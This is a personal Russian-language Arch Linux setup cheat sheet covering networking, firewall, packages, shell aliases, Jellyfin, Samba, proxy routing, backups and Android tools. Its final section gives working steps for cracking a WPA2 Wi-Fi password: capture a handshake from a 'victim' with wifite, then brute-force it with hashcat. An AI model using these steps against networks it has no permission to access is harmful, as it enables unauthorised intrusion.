```ini
# #######################################################################################
#                                                                                       #
#   Arch Linux                                                                          #
#   Kernel: 7.3.6                                                                       #
#                                                                                       #
# #######################################################################################
```

# Сеть

```bash
ip a

nmtui

nmap -sn IP_АДРЕС_ПОДСЕТИ/ИНДЕКС
```

- `ip a`: вывод сетевых интерфейсов и IP-адресов.
- `nmtui`: текстовый интерфейс для настройки NetworkManager.
- `nmap -sn`: поиск активных устройств в локальной сети.

## Подключение к Wi-Fi

```bash
iwctl

device list

station ИМЯ_АДАПТЕРА scan

station ИМЯ_АДАПТЕРА get-networks

station ИМЯ_АДАПТЕРА connect ИМЯ_СЕТИ
```

- `iwctl`: запуск консоли iwd для управления Wi-Fi.
- `device list`: вывод названий адаптеров.
- `scan`: сканирования сети.
- `get-networks`: вывод всех Wi-Fi-сетей, которые отсканировал `scan`.
- `connect ИМЯ_СЕТИ`: подключение к сети.

Проверка работоспособности сети:

```bash
ping archlinux.org
```

## Выключение IPv6

Редактируем конфигурацию:

```bash
sudo nano /etc/sysctl.d/99-custom.conf
```

```ini
net.ipv6.conf.all.disable_ipv6 = 1
net.ipv6.conf.default.disable_ipv6 = 1
```

Применение изменений:

```bash
sudo sysctl -p /etc/sysctl.d/99-custom.conf
```

## Включение firewall

```bash
sudo systemctl enable --now ufw.service

sudo ufw default deny incoming

sudo ufw default allow outgoing

sudo ufw enable

sudo ufw status verbose
```

- `deny incoming`: запрет входящих подключений. Для разрешения добавляем порт `ufw allow порт/tcp`, также  можно удалить `ufw delete номер`.
- `allow outgoing`: разрешение на исходящие подключения.
- `status verbose`: проверка, чтобы убедиться, что всё работает.

---

# Установка пакетов

Перед установкой лучше прописать, для обновления ключей:

```bash
sudo pacman -Sy archlinux-keyring
```

Установка пакетов:

```bash
sudo pacman
yay
```

- для установки пакетов используем флаг `-S`, к примеру так: `sudo pacman -S пакет`, также с yay: `yay -S пакет`.
- для удаления пакетов используется флаг `-Rns`. `-n` запрещает сохранять резервные конфигурационные файлы, `-s` удаляет ненужные зависимости.

Установка yay:

```bash
git clone https://aur.archlinux.org/yay.git
cd yay
makepkg -si
cd ..
rm -rf yay
```

Пакеты yay:

- `cameractrls-bin`: для вебки.
- `brave-bin`: браузер.
- `ventoy-bin`: для ISO образов.
- `cnrdrvcups-lb-bin`: для принтеров.
- `throne-bin`: прокси клиент.
- `protonup-qt`: для windows игр.
- `protontricks`: для старых windows игр.
- `cassette-bin`: для Яндекс Музыки.

Пакеты pacman:

- `cliphist`: менеджер буфера обмена.
- `eza`: для красивого ls.
- `awww`: для обоев рабочего стола.
- `fastfetch`: информация о системе в терминале.
- `reflector`: для зеркал.
- `code`: это VS Code.
- `pacman-contrib`: очистка пакетов через paccache.
- `openbsd-netcat`: локальный обменник сообщениями.
- `ufw`: firewall, защита сети.
- `htop`: сводка о внутренностях пк.
- `openssh`: для генерации ssh ключей.
- `udisks2, udiskie`: для монтирования дисков.
- `smartmontools`: для проверки дисков.
- `nmap`: для скана сети активные IP-адреса.
- `unarchiver`: предпросмотр архивов.
- `gvfs`: для работы с USB, корзиной и т.д. для файловых менеджеров.
- `gvfs-mtp android-tools usbutils android-udev binutils cpio gzip xz zstd inetutils dtc`: для работы с Android по USB.
- `gvfs-afc`: для работы с iPhone по USB.
- `tumbler`: генерирует миниатюры изображений и видео.
- `ffmpegthumbnailer`: делает превью видео.
- `easyeffects lsp-plugins-lv2 calf mda.lv2 zam-plugins-lv2 distrho-ports-lv2 infamous-plugins-lv2`: для калибровки звука микрофона или наушников.
- `samba`: для шейра папок.
- `docker docker-compose`: контейнер для приложений.
- `timeshift`: для создания снимков системы.
- `thunar thunar-archive-plugin thunar-volman`: для файлового менеджера Thunar.
- `cups cups-filters ghostscript gsfonts sane simple-scan qpdf`: для принтеров.
- `upower`: для вывода информации о батарее ноутбука.
- `winetricks mesa-utils lib32-nvidia-utils lib32-mesa-utils`: для запуска старых игр.
- `bluetui bluez bluez-utils`: bluetooth.
- `clamav`: антивирус, для проверки файлов.
- `hashcat hcxdumptool hcxtools cowpatty reaver wifite`: для манипуляций с сетью.

## Шрифты

- `ttf-liberation ttf-dejavu`
- `noto-fonts`
- `ttf-jetbrains-mono-nerd`
- `ttf-font-awesome`
- `noto-fonts-emoji`
- `noto-fonts-cjk`
- `noto-fonts-extra`
- `ttf-nerd-fonts-symbols`
- `ttf-firacode-nerd`

Для красивого шрифта в системе:

```bash
fc-match "JetBrainsMono Nerd Font" && fc-match "Symbols Nerd Font"

gsettings set org.gnome.desktop.interface font-name "JetBrainsMono Nerd Font 11"
```

## Фон Thunar

Для чёрного фона Thunar:

```bash
cd /tmp

git clone https://github.com/vinceliuice/Colloid-gtk-theme.git

cd Colloid-gtk-theme

./install.sh -t default -c dark --tweaks black -d ~/.themes
```

---

# Настройки терминала

Редактируем файл конфигурации для удобного использования терминала:

```bash
nano ~/.bashrc
```

Конфигурация:

```ini
[[ $- != *i* ]] && return

alias ls='eza -a --icons --color=always --group-directories-first'
alias ll='eza -al --icons --color=always --group-directories-first'
alias grep='grep --color=auto'

fix-mirrors() {
    sudo reflector \
        --latest 20 \
        --country Russia,Germany,Netherlands \
        --age 12 \
        --protocol https \
        --sort rate \
        --save /etc/pacman.d/mirrorlist
}

null() {
    echo ":: Обновление ключей Arch Linux..."
    sudo pacman -Sy --needed --noconfirm archlinux-keyring || return

    echo ":: Запуск обновления системы..."
    yay -Syu --devel || {
        fix-mirrors
        echo ":: Повторная попытка обновления..."
        yay -Syu --devel || return
    }

    echo ":: Очистка кэша пакетов..."
    sudo paccache -r -k 2

    echo ":: Удаление ненужных AUR-зависимостей..."
    yay -Yc || true
    
    echo ":: Сохранение списка установленных пакетов..."
    pacman -Qqen | sort > ~/.pkg_native.txt
    pacman -Qqem | sort > ~/.pkg_aur.txt

    echo ":: Готово."
}

PS1='[\u@\h \W]\$ '
fastfetch
```

- `fix-mirrors`: нужен для качественного обновления зеркал. В параметре `country` подберите ближайшие для вас страны, для лучшей скорости загрузки.
- `null`: предназначен для полного обновления системы.
- `fastfetch`: при каждом запуске терминала - выводит информацию о системе.

Применение настроек:

```bash
source ~/.bashrc
```

---

# Настройка программ

## Brave

Редактируем конфигурацию:

```bash
nano ~/.config/brave-flags.conf
```

```ini
--ozone-platform-hint=auto
--password-store=basic
--enable-features=WaylandWindowDecorations
--disable-gpu-driver-bug-workarounds
```

- `ozone-platform-hint`: автоматически определяет вашу графическую платформу.
- `password-store`: отключение использования системного хранилища паролей, gnome, kwallet.
- `enable-features`: включает рисование рамок и кнопок управления окном браузером через Wayland.
- `disable-gpu-driver-bug-workarounds`: отключает костыли, которые Chromium применяет для конкретных драйверов видеокарт, если знает, что в них есть баги.

- также желательно выключить QUIC: brave://flags/#enable-quic

## Vesktop

Если при запуске `Vesktop` серый экран:

```bash
nano ~/.config/vesktop-flags.conf
```

```ini
--ozone-platform-hint=auto
--password-store=basic
--enable-features=WaylandWindowDecorations
--disable-gpu-driver-bug-workarounds
```

## Jellyfin

Создаём конфиги:

```bash
mkdir -p ~/jellyfin/config
mkdir -p ~/jellyfin/cache
sudo mkdir -p /etc/samba
sudo nano /etc/samba/smb.conf
```

```ini
[global]
   map to guest = Bad User
   usershare allow guests = yes

[Video]
   path = /home/ИМЯ_ПОЛЬЗОВАТЕЛЯ/Videos
   read only = yes
   guest ok = yes
   force user = ИМЯ_ПОЛЬЗОВАТЕЛЯ
```

Добавление Samba в автозапуск и перезапускаем docker:

```bash
sudo systemctl enable --now smb.service nmb.service
sudo systemctl restart docker
```

Прописываем параметры docker:

```bash
nano ~/jellyfin/docker-compose.yml
```

```yaml
services:
  jellyfin:
    image: jellyfin/jellyfin:latest
    container_name: jellyfin
    user: 1000:1000
    network_mode: host
    restart: unless-stopped
    volumes:
      - $HOME/jellyfin/config:/config
      - $HOME/jellyfin/cache:/cache
      - $HOME/Videos:/media:ro
    environment:
      - NVIDIA_VISIBLE_DEVICES=all
      - NVIDIA_DRIVER_CAPABILITIES=all
    deploy:
      resources:
        reservations:
          devices:
            - driver: nvidia
              count: all
              capabilities: [gpu]
```

Запускаем docker:
```bash
docker compose up -d
```

Выставляем параметры уже на сервере http://localhost:8096:

- `Добавить медиатеку`: +
- `Playback`: Transcoding
- `Hardware acceleration`: Nvidia NVENC
- `Enable hardware decoding for`: все галочки
- `Enable enhanced NVDEC decoder`: +
- `Enable hardware encoding`: +
- `Allow encoding in HEVC format`: +
- `Enable Tone mapping`: +
- `Encoding preset`: superfast
- `Throttle Transcoding`: +

Примечания:

- если видео выводит мало кадров, установите значение `Лимит битрейта` — 15 Мбит/с
- если в системе установлен пакет `ufw` с параметром `deny incoming`, то нужно открыть порт 8096 `sudo ufw allow 8096/tcp`.

## CUPS

```bash
sudo systemctl enable --now cups

yay -S cnrdrvcups-lb-bin
```

Настройка: 
1. Открываем веб интерфейс http://localhost:631 
2. Переходим во вкладки Администрирование - Добавить принтер.

## Throne

Даём права ядру sing-box для работы TUN-режима

```bash
sudo chown root:root /opt/Throne/ThroneCore
sudo chmod u+s /opt/Throne/ThroneCore
```

В `Настройки маршрутизации`, заходим в профиль `Default` и настраиваем такую схему, чтобы прокси работал по правилам:

- `Outbound по умолчанию`: direct
- `Напрямую`: —
- `Блокировать`: —
- `Warp-bypass`: —
- `Прокси`:

```ini
domain:grok.com
domain:x.ai
suffix:wallhere.com
ruleset:geoip-cloudflare
ruleset:geosite-facebook
ruleset:geosite-fandom
ruleset:geosite-github
ruleset:geosite-google-gemini
ruleset:geosite-instagram
ruleset:geosite-intel
ruleset:geosite-openai
ruleset:geosite-rutracker
ruleset:geosite-telegram
ruleset:geosite-twitter
ruleset:geosite-whatsapp
ruleset:geosite-youtube
processPath:/opt/vesktop/vesktop
```

- в `Прокси` привёл примеры правил.

```text
Таким образом, маршрутизация трафика, этих правил, будет проходить через сервер, а всё остальное по умолчанию, к примеру через домашний маршрутизатор.
```

В настройках маршрутизации, заходим в DNS и там выставляем данные параметры:

- `Удалённый DNS`: tls://8.8.8.8
- `DNS для прямых запросов`: 77.88.8.8
- `DNS сервер по умолчанию`: direct
- `Cache Capacity`: 65536
- `Включить DNS-маршрутизацию`: ✓

## Timeshift

Для того чтобы сделать полный снимок системы, включая директорию `/home`, требуется прописать конфигурацию:

```bash
sudo nano /etc/timeshift/timeshift.json
```

Добавляем параметр в `exclude`:

```ini
  "exclude" : [
    " + /home/ИМЯ_ПОЛЬЗОВАТЕЛЯ/**",
    "+ /root/**"
  ],
```

Создаём снимок системы:

```bash
sudo timeshift --create --comments "Full backup with home"
```

Восстановление снимков:

```bash
mount /dev/ИМЯ_ДИСКА /mnt/boot

sudo timeshift --restore
```

- имя диска можно узнать командой `lsblk`

## Bluetooth

Автозапуск `Bluetooth`:

```bash
sudo systemctl enable --now bluetooth.service
```

---

# Прочее

## Поиск файлов

```bash
sudo find / \( -iname "ИМЯ" -o -iname "ИМЯ2.*" \) 2>/dev/null
```

- в `ИМЯ2.*` символ `*` говорит системе искать файлы с любыми символами после `.`, к примеру `photo.jpg` и `photo.jpeg`.

## Wpctl

```bash
wpctl status

wpctl set-default НОМЕР
```

- `status`: вывод списка аудио и видео, `*` - дефолт.
- `set-default`: поменять дефолтное значение.

## Oblivion Lost Remake 3.0

Узнаём Wine Prefix ID игры:

```bash
protontricks -l
```

- перед этим сначала запускаем игру, посредством добавления .exe в библиотеку Steam и активации Совместимости с Proton.
- это нужно для создания Wine-префикса.

Ставим нужные драйвера:

```bash
protontricks 4269973641 d3dx9 openal d3dcompiler_43
```

Добавляем параметры запуска в Steam:

```ini
PULSE_LATENCY_MSEC=60 WINEDLLOVERRIDES="openal32=n,b;dsound=n,b" %command% -ltx user_risotto.ltx -simple_script_lua_debug -simple_lua_debug
```

## Восстановление системы через Timeshift с Live USB

Восстановление снимков с LUKS-контейнера:

```bash
cryptsetup open /dev/ИМЯ_РАЗДЕЛА cryptroot

mount /dev/mapper/cryptroot /mnt

sudo timeshift --snapshot-device /dev/mapper/cryptroot --restore
```

## Документы

Чтобы отделить определённые страницы в файле `.pdf`:

```bash
qpdf documents.pdf --pages . 4-8 -- diplom.pdf
```

- извлекает страницы с 4 по 8 из `documents.pdf` и сохраняет как `diplom.pdf`.

Для сжатия файла:

```bash
gs -sDEVICE=pdfwrite -dCompatibilityLevel=1.4 -dPDFSETTINGS=/ebook -dNOPAUSE -dQUIET -dBATCH -sOutputFile=compressed_part-1.pdf part-1.pdf
```

- сжимает `part-1.pdf` с оптимальным качеством и сохраняет как `compressed_part-1.pdf`.

## Timedatectl

Если нужно поменять время в системе:

```bash
timedatectl list-timezones

sudo timedatectl set-timezone Europe/Moscow
```

- `list-timezones`: список доступных временных зон.
- `set-timezone`: установка нужной временной зоны.

## Android tools

```bash
adb shell pm list packages

adb shell pm uninstall --user 0 ИМЯ_ПАКЕТА

adb shell cmd package install-existing --user 0 ИМЯ_ПАКЕТА

adb install ИМЯ.apk

```

- `list packages`: список всех установленных пакетов.
- `uninstall`: удаление пакета.
- `install-existing`: возврат удалённого пакета.
- `install`: установка APK. Предварительно нужно перейти в директорию где он находится.

### Как вытащить APK приложения с Google Play

Вытаскиваем APK:

```bash
PKG="ИМЯ_ПАКЕТА"
DEST="$HOME/android-audit/$PKG"

mkdir -p "$DEST"

adb shell pm path "$PKG" \
  | tr -d '\r' \
  | sed 's/^package://' \
  | while IFS= read -r path; do
      [ -n "$path" ] && adb pull "$path" "$DEST/"
    done
```

Переходим в директорию где лежит APK:

```bash
cd "$DEST"
```

Если приложение состоит из нескольких APK:

```bash
adb install-multiple -r ./*.apk
```

Если у вас только один универсальный base.apk:

```bash
adb install -r base.apk
```

- флаг `-r` устанавливает APK с заменой старого.

## Upower

Вывод информации о батарее ноутбука:

```bash
upower -i $(upower -e | grep BAT)

upower -d
```

## Ventoy, udisks2, udiskie, smartmontools

```bash
lsblk

sudo smartctl -a /dev/ИМЯ_ДИСКА

sudo umount /dev/ИМЯ_ДИСКА

sudo ventoy -i /dev/ИМЯ_ДИСКА
```

- `lsblk`: список всех дисков и их разделов, видимых системе, к примеру `sda`.
- `smartctl -a`: вывод информации о конкретном диске.
- `umount`: размонтировать диск.
- `ventoy -i`: установить Ventoy на диск. ВНИМАНИЕ: Стирает все данные на накопителе!

## Netcat

Пример для работы между двумя компьютерами:

ПК1:

```bash
nc -l -p 9999
```

ПК2:

```bash
nc IP_АДРЕС_ПК1 9999
```

- `-l -p`: флаги включающие прослушивание на порту первого компьютера, обычно для netcat это 9999 порт.
- `nc IP_АДРЕС_ПК1`: подключение к слушающему узлу, чтобы узнать `IP_АДРЕС_ПК1` пропишите `ip a`.

## ClamAV

Обновление базы сигнатур:

```bash
sudo freshclam
```

Проверка диска на вирусы:

```bash
clamscan --recursive --infected --log="$HOME/clamav-transcend.log" '/run/media/ИМЯ_ПОЛЬЗОВАТЕЛЯ/Transcend'
```

Безопасное монтирование раздела, для просмотра:

```bash
udisksctl mount -b /dev/ИМЯ_РАЗДЕЛА --options ro,noexec,nodev,nosuid
```

## Взлом пароля WiFi-сети, с перехваченного handshake на WPA-2

Запускаем `wifite`, выбираем жертву и ждём пока будет перехвачено подключение, для последующего взлома пароля.

Далее переходим в директорию с `handshake`:

```bash
cd $HOME/hs
```

Конвертируем handshake (один раз):

```bash
hcxpcapngtool -o hash.hc22000 handshake_....cap
```

Запускаем перебор пароля для всех возможных комбинаций цифр от 0 до 9, длинной в 8 символов:

```bash
hashcat -m 22000 hash.hc22000 -a 3 '?d?d?d?d?d?d?d?d' -w 3
```

---